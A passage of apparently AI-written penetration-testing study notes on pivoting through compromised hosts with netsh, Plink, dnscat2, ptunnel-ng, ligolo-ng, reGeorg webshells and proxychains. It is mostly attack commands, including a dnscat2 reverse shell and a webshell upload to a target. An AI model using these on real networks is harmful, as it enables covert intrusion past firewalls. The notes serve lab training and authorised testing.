netsh.exe interface portproxy add v4tov4 listenport=8080 listenaddress=10.129.15.150 connectport=3389 connectaddress=172.16.5.25

:: Windows Firewall still filters the listen port — open it, or the forward "works" but nothing connects
netsh advfirewall firewall add rule name="pp8080" dir=in action=allow protocol=TCP localport=8080

:: Verify
netsh.exe interface portproxy show v4tov4

:: Connect from attacker via RDP through pivot
::   xfreerdp /v:10.129.15.150:8080 /u:victor /p:pass@123

:: Cleanup — the rule and the proxy both persist across reboots
netsh.exe interface portproxy delete v4tov4 listenport=8080 listenaddress=10.129.15.150
netsh advfirewall firewall delete rule name="pp8080"
```
portproxy is **TCP only** (no UDP), and `v4tov4` is the usual form; `v4tov6`/`v6tov4` exist for mixed stacks.

### Plink (Windows SSH client — PuTTY CLI)

```cmd
plink -ssh -D 9050 ubuntu@10.129.15.50
:: Non-interactive shell? plink hangs on the unknown-host-key prompt. Pre-accept it:
plink -ssh -batch -hostkey SHA256:<fp> -N -D 9050 ubuntu@10.129.15.50
:: (older plink: echo y | plink ...)
```
Kali ships a Windows build at `/usr/share/windows-resources/binaries/plink.exe`.

> [!tip] **Modern Windows has OpenSSH built in** (Windows 10 1809+ / Server 2019+) — `C:\Windows\System32\OpenSSH\ssh.exe`. So `ssh -D 9050`, `ssh -L`, and `ssh -R` often work on a Windows pivot with **no Plink needed**. Check with `where ssh` / `ssh -V`.

### SocksOverRDP (pivot through RDP sessions)

Uses RDP Dynamic Virtual Channels to tunnel SOCKS through an existing RDP session.

1. RDP into the pivot host: `xfreerdp /v:172.16.5.19 /u:victor /p:pass@123`
2. On the pivot — register the client plugin (it loads into `mstsc.exe`): `regsvr32.exe SocksOverRDP-Plugin.dll`
3. From the pivot, `mstsc` into the internal host — the plugin activates on connect.
4. On the internal host — copy over and run the server as admin: `SocksOverRDP-Server.exe`
5. Back on the pivot, confirm the SOCKS listener (fixed port 1080): `netstat -antb | findstr 1080`
6. Point Proxifier (or any SOCKS-aware tool) on the pivot at `127.0.0.1:1080`.

---

## macOS Pivoting Tools

A compromised Mac is a Unix pivot — most of this note works unchanged, with a few swaps:

| Need | macOS answer |
|---|---|
| SSH `-L`/`-R`/`-D`, ProxyJump | **native** — macOS ships OpenSSH; identical syntax to Linux |
| ligolo-ng agent | `darwin_amd64` **and** `darwin_arm64` (Apple Silicon) builds in releases — same console workflow |
| chisel | `darwin_amd64` / `darwin_arm64` builds; or `brew install chisel` |
| sshuttle (transparent) | works, but auto-selects the **`pf`** method (BSD packet filter), not Linux `nat`/iptables — needs root for `pfctl` |
| Windows `netsh portproxy` | no equivalent; use `pf` rdr rules or just socat |

```bash
# socat is NOT shipped with macOS — brew install socat, or drop a static build.
# Built-in fallbacks: ssh -L/-R/-D (native), or BSD nc (one connection, no fork)
socat TCP4-LISTEN:8080,fork TCP4:172.16.5.19:8443
```

> [!note] Internal routing from the Mac itself (`route add -net ...`) uses BSD `route` syntax, not iproute2 `ip route`. For scanning *through* the Mac, ligolo-ng's TUN interface runs on **your** attack box regardless of the pivot's OS — so the pivot being macOS changes only which `agent` binary you drop.

---

## DNS Tunneling (dnscat2)

Covert C2 channel over DNS. Bypasses firewalls that only allow DNS traffic.

```bash
# Attacker — start server (Kali package: sudo apt install dnscat2-server → `dnscat2-server`)
sudo dnscat2-server --dns host=10.10.14.18,port=53,domain=inlanefreight.local --no-cache
# it prints a pre-shared secret — clients must supply it (or set your own with --secret=<value>)

# Windows pivot — PowerShell client
git clone https://github.com/lukebaggett/dnscat2-powershell.git
Import-Module .\dnscat2.ps1
Start-Dnscat2 -DNSserver 10.10.14.18 -Domain inlanefreight.local -PreSharedSecret <key> -Exec cmd

# In dnscat2 server — drop to CMD shell
window -i 1
```

**Pivoting through it — `listen` is dnscat2's `ssh -L`.** Inside a session window:

```text
listen 127.0.0.1:2222 172.16.5.19:22     # attacker 127.0.0.1:2222 → (via DNS) → 172.16.5.19:22
listen 3389 172.16.5.25:3389             # local host defaults to 0.0.0.0 — prefer the 127.0.0.1 form
```
Then `ssh -p 2222 user@127.0.0.1`. Expect single-digit KB/s — fine for SSH/RDP control, not for bulk transfer.

---

## ICMP Tunneling (ptunnel-ng)

Encapsulates TCP inside ICMP echo packets. Bypasses firewalls that block all TCP/UDP but allow ping.

```bash
# Kali: sudo apt install ptunnel-ng (the installed-by-default `ptunnel` is the old, incompatible original)
# Transfer to pivot host (build statically if the pivot's libc differs)
scp -r ptunnel-ng ubuntu@10.129.202.64:~/

# Pivot host — start server
sudo ./ptunnel-ng -r10.129.202.64 -R22

# Attacker — connect through ICMP tunnel
sudo ./ptunnel-ng -p10.129.202.64 -l2222 -r10.129.202.64 -R22

# Now SSH through the ICMP tunnel → creates SOCKS proxy
ssh -D 9050 -p2222 -l ubuntu 127.0.0.1

# Use via proxychains
proxychains nmap -sV -sT 172.16.5.19 -p3389
```

---

## Double Pivot — Scenario Overview

Goal: Attacker → Pivot1 → Pivot2 → Internal target (three hops)

```mermaid
flowchart LR
    Atk["Attacker"] --> P1
    subgraph P1["Pivot1 — dual-homed"]
        direction TB
        P1e["10.129.x.x"]
        P1i["172.16.5.129"]
    end
    P1 -->|"route 172.16.5.0/24"| P2
    subgraph P2["Pivot2 — dual-homed"]
        direction TB
        P2e["172.16.5.19"]
        P2i["172.16.6.x"]
    end
    P2 -->|"route 172.16.6.0/24"| T["Target<br/>172.16.6.10"]
```

### With ligolo-ng (recommended)

```bash
# 1. Attacker — start proxy, then create the interface + route Pivot1's subnet (console, v0.6+)
sudo ./proxy -selfcert -laddr 0.0.0.0:11601
#   ligolo-ng » interface_create --name ligolo
#   ligolo-ng » interface_add_route --name ligolo --route 172.16.5.0/24

# 2. Pivot1 — run agent back to attacker
./agent -connect 10.10.14.x:11601 -ignore-cert

# 3. Attacker console — select Pivot1's session and start its tunnel
#   ligolo-ng » session          (pick Pivot1)
#   [Agent1] » tunnel_start --tun ligolo

# 4. Pivot1 console — add a listener so Pivot2 can connect back THROUGH Pivot1
#   [Agent1] » listener_add --addr 0.0.0.0:11601 --to 127.0.0.1:11601

# 5. Transfer agent to Pivot2 (reachable via 172.16.5.x now); Pivot2 connects to Pivot1's listener
./agent -connect 172.16.5.19:11601 -ignore-cert

# 6. Attacker console — new session (Pivot2) appears; make a 2nd interface + route the deeper subnet
#   ligolo-ng » interface_create --name ligolo2
#   ligolo-ng » interface_add_route --name ligolo2 --route 172.16.6.0/24
#   ligolo-ng » session          (pick Pivot2)
#   [Agent2] » tunnel_start --tun ligolo2
```

### With SSH -J (simpler for SSH-only chains)

```bash
ssh -J user@pivot1,user@pivot2 user@172.16.6.10
```

### With nested SSH tunnels (manual)

```bash
# On attacker — forward local 8022 → pivot1:22
ssh -L 8022:pivot2:22 user@pivot1 -N

# Then in another terminal — SSH to pivot2 via the forwarded port
ssh -p 8022 user@localhost -D 9050 -N

# Now proxychains routes through pivot1 → pivot2
```

---

## reGeorg (HTTP Tunnel via Webshell)

When no direct TCP egress is available from the pivot but the web server accepts uploads — drop a tunnel webshell and SOCKS proxy through HTTP requests.

```bash
# Clone
git clone https://github.com/sensepost/reGeorg.git

# Upload the appropriate webshell to the target's web root
# PHP:  tunnel.php
# ASPX: tunnel.aspx
# JSP:  tunnel.jsp
# Tomcat: tunnel.war → extract tunnel.jsp into webroot

# Start the SOCKS proxy — points at the uploaded shell
# (original sensepost/reGeorg is Python2; use the py3 fork or `python2 reGeorgSocksProxy.py`)
python2 reGeorgSocksProxy.py -p 1080 -u http://target.com/tunnel.php

# Use via proxychains
# /etc/proxychains.conf: socks5 127.0.0.1 1080
proxychains nmap -sT -Pn -p22,445,3389 172.16.5.19
```

> [!note] reGeorg tunnels TCP over HTTP POST requests. It's slow but works when only port 80/443 egress is allowed. Requires a web shell upload vector (file upload vuln, LFI write, CMS plugin upload, etc.).

### Neo-reGeorg (maintained successor)

The original is unmaintained Python 2 and its tunnel file is unauthenticated — anyone who finds `tunnel.php` gets your proxy. [Neo-reGeorg](https://github.com/L-codes/Neo-reGeorg) keys the tunnel and runs on Python 3:

```bash
git clone https://github.com/L-codes/Neo-reGeorg.git && cd Neo-reGeorg
python3 neoreg.py generate -k 'S0meLongKey'          # → neoreg_servers/tunnel.{php,aspx,ashx,jsp,jspx,go}
# upload the matching tunnel.* to the target web root, then:
python3 neoreg.py -k 'S0meLongKey' -u http://target.com/uploads/tunnel.php -p 1080    # SOCKS5 on 127.0.0.1:1080
proxychains -q nmap -sT -Pn -p22,445,3389 172.16.5.19
```
Remove the tunnel file when you're done — it's an access path you've added to the client's web server; record it in your artefact log.

---

## Multi-Hop Proxychains

When you have two independent SOCKS proxies pointing at different pivot hops, chain them in `/etc/proxychains4.conf`. Traffic goes through each proxy in order.

```bash
# /etc/proxychains4.conf — chain two pivots
# Hop 1: a SOCKS listener on YOUR box (chisel reverse / ssh -D to pivot1)
# Hop 2: a SOCKS listener running ON pivot2, addressed by its INTERNAL IP

[ProxyList]
socks5  127.0.0.1   1080    # hop 1 — local listener into pivot1
socks5  172.16.5.19 1080    # hop 2 — pivot2's own SOCKS, dialled BY pivot1
```

```bash
# Verify chain is working
proxychains4 curl http://172.16.6.10    # only reachable via pivot1 → pivot2

# Use tools normally — proxychains handles the chain transparently
proxychains4 crackmapexec smb 172.16.6.0/24
proxychains4 xfreerdp /v:172.16.6.25 /u:admin /p:pass@123
```

> [!warning] **Only hop 1 is addressed from your box.** Every later entry is dialled *by the proxy before it*, so hop 2's address must be reachable **from pivot1** — normally pivot2's internal IP (`172.16.5.19`), never a second `127.0.0.1`. Writing `127.0.0.1` twice tells pivot1 to connect to *its own* loopback, which only works if the second proxy happens to run on pivot1 itself. Get pivot2's SOCKS listening on an interface pivot1 can reach (`ssh -D 0.0.0.0:1080` there, or chisel), then address it by that IP.

> [!tip] `strict_chain` is the active default in Kali's `/etc/proxychains4.conf` (verified) — all proxies are used in order and the chain fails loudly if one is unreachable. Switch to `dynamic_chain` if a proxy may be offline. `proxy_dns` is also on by default, so DNS resolves through the chain.

---

## Other Modern Tunneling Tools

Beyond the CPTS toolkit above, these come up constantly in real engagements — know they exist and what niche they fill:

| Tool | Niche |
|---|---|
| [gost](https://github.com/go-gost/gost) | Swiss-army Go relay — chains TCP/UDP/TLS/WS/QUIC, multi-hop, load balancing; the most flexible single binary |
| [frp](https://github.com/fatedier/frp) | Fast Reverse Proxy — production-grade reverse tunneling with a config file; extremely common on compromised infra |
| [wstunnel](https://github.com/erebe/wstunnel) | Tunnels over **WebSocket** (looks like normal HTTPS traffic) — best for egress that only allows web protocols / passes through proxies |
| [iodine](https://github.com/yarrick/iodine) | Full IP-over-DNS tunnel — more mature than dnscat2 when you need a routable link, not just C2 |

---

## Tool Selection Guide

| Scenario | Recommended tool |
|----------|----------------|
| Quick SOCKS proxy, Linux pivot | `ssh -D` + proxychains |
| Fast scanning through pivot | ligolo-ng (TUN interface, no proxychains) |
| Reach the pivot's own 127.0.0.1 services | ligolo-ng route to `240.0.0.1/32` |
| HTTP(S) egress only, pivot can run a binary | chisel (reverse, `--auth`) |
| HTTP only, you can upload to the web root but can't run a binary | Neo-reGeorg |
| Only egress is an authenticating NTLM proxy | rpivot (`--ntlm-proxy-ip`); chisel's `--proxy http://user:pass@…` only covers Basic-auth proxies |
| UDP services (DNS/SNMP) through the pivot | chisel `/udp` remote, chisel `udpsocks`, or ligolo-ng |
| WebSocket-only egress / strict web proxy | wstunnel |
| Windows pivot, no SSH | netsh, Plink, or chisel Windows binary (modern Win has built-in `ssh`) |
| Multiple network hops | ligolo-ng (listener_add) or SSH -J |
| Firewall blocks all but DNS | dnscat2 / iodine |
| Firewall blocks all but ICMP | ptunnel-ng |
| Transparent routing without proxychains | sshuttle |
| Pivoting already in Metasploit session | autoroute + socks_proxy |
| macOS pivot box | native `ssh`, ligolo/chisel `darwin` builds, sshuttle (`pf`) |

---

## Quick Reference Checklist

```bash
INITIAL RECON FROM PIVOT
[ ] ip a / ifconfig — find additional interfaces/subnets
[ ] ip route / netstat -r — routing table
[ ] arp -a — cached adjacent hosts
[ ] Ping sweep internal subnet(s); TCP sweep 22/445/3389 if ICMP is dropped

SSH TUNNELING
[ ] ssh -D 9050 <pivot> → dynamic SOCKS, configure proxychains
[ ] ssh -L <local>:<target>:<port> <pivot> → single port forward
[ ] ssh -R <pivot_port>:0.0.0.0:<local_port> <pivot> → reverse tunnel
[ ] ssh -J <pivot> <internal> → ProxyJump direct access

LIGOLO-NG (preferred for scanning; v0.6+ console workflow)
[ ] sudo apt install ligolo-ng ligolo-ng-common-binaries   (agents for every OS in /usr/share/ligolo-ng-common-binaries/)
[ ] sudo ligolo-proxy -selfcert -laddr 0.0.0.0:11601
[ ] ./agent -connect <attacker>:11601 -ignore-cert   (or -accept-fingerprint; -bind on the agent if no egress)
[ ] interface_create --name ligolo
[ ] interface_add_route --name ligolo --route <subnet>
[ ] session  → pick agent → tunnel_start --tun ligolo
[ ] Reach pivot's own localhost: interface_add_route --name ligolo --route 240.0.0.1/32
[ ] For double pivot: listener_add --addr 0.0.0.0:11601 --to 127.0.0.1:11601, then a SECOND interface for the new session

CHISEL
[ ] Reverse: chisel server --reverse -v -p 9001 --auth user:pass (attacker)
[ ] ./chisel client --auth user:pass <attacker>:9001 R:socks (pivot)
[ ] R: port forwards bind all interfaces — use R:127.0.0.1:<port>:<host>:<port>
[ ] Configure proxychains: socks5 127.0.0.1 1080

METASPLOIT
[ ] use auxiliary/server/socks_proxy → background SOCKS
[ ] use post/multi/manage/autoroute  (or: route add <subnet> <session>) → route subnet through session
[ ] portfwd add → single port forward from meterpreter

WINDOWS PIVOT
[ ] netsh portproxy → built-in, admin + iphlpsvc + firewall rule; clean up both
[ ] Plink → PuTTY SSH SOCKS proxy
[ ] chisel Windows binary → same as Linux
```

---

*Created: 2026-02-27*
*Updated: 2026-12-21*
*Model: claude-opus-5-5*
